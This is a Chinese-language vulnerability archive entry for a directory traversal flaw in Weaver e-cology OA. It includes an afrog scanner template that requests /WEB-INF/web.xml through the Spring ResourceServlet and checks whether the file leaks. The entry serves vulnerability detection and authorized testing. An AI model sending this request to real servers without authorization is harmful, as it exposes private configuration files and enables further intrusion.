---
title: 'e-cology-springframework-directory-traversal: 泛微OA e-cology springframework 目录遍历'
cve: ''
severity: 高危
type: ''
vendor: 泛微
product: e-cology springframework
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/e-cology-springframework-directory-traversal.yaml
biupoc_url: https://poc.biu.life/ti/HQeEJrPFC5jcJ2RMdW4iVJjyBOpH7xfdAYIRjWHrgeRvffYC_ESvAyACGj0l4D8hMwCcXMPCMoV3pM8Hx-oshPCtvlYKovyvv8UqtW8TPP8Y5Zp9f7gzh36WoP3ixBQvkBL0ng
references:
- https://github.com/adysec/POC/blob/main/wpoc/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEOA-E-Cology-JqueryFileTree.jsp%E7%9B%AE%E5%BD%95%E9%81%8D%E5%8E%86%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/pursue-security/p/17677300.html
- https://qkl.seebug.org/category/directory-listing?page=1
- https://www.ddosi.org/afrog/
- https://www.cnblogs.com/pursue-security/p/17677229.html
- https://github.com/adysec/POC
---

# e-cology-springframework-directory-traversal: 泛微OA e-cology springframework 目录遍历

> 数据来源：[BiuPoC](https://poc.biu.life/ti/HQeEJrPFC5jcJ2RMdW4iVJjyBOpH7xfdAYIRjWHrgeRvffYC_ESvAyACGj0l4D8hMwCcXMPCMoV3pM8Hx-oshPCtvlYKovyvv8UqtW8TPP8Y5Zp9f7gzh36WoP3ixBQvkBL0ng) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：e-cology springframework
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

泛微OA e-cology springframework 目录遍历 app="Weaver-OA"

## PoC

```yaml
id: e-cology-springframework-directory-traversal

info:
  name: 泛微OA e-cology springframework 目录遍历
  author: l1nk3r
  severity: critical
  description: |-
    泛微OA e-cology springframework 目录遍历  app="Weaver-OA"
  reference:
    - https://www.weaver.com.cn/cs/securityDownload.asp
  tags: ecology,directory-traversal
  created: 2023/06/23

rules:
  r0:
    request:
      method: GET
      path: /weaver/org.springframework.web.servlet.ResourceServlet?resource=/WEB-INF/web.xml
    expression: response.status == 200 && response.body.bcontains(b"<url-pattern>/weaver/")
expression: r0()
```

独立文件：[`pocs/2025/2025_e-cology-springframework-directory-traversal-泛微oa-e-cology-springframework-目录遍历.yaml`](../../pocs/2025/2025_e-cology-springframework-directory-traversal-泛微oa-e-cology-springframework-目录遍历.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/e-cology-springframework-directory-traversal.yaml
- https://github.com/adysec/POC/blob/main/wpoc/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEOA-E-Cology-JqueryFileTree.jsp%E7%9B%AE%E5%BD%95%E9%81%8D%E5%8E%86%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/pursue-security/p/17677300.html
- https://qkl.seebug.org/category/directory-listing?page=1
- https://www.ddosi.org/afrog/
- https://www.cnblogs.com/pursue-security/p/17677229.html
- https://github.com/adysec/POC
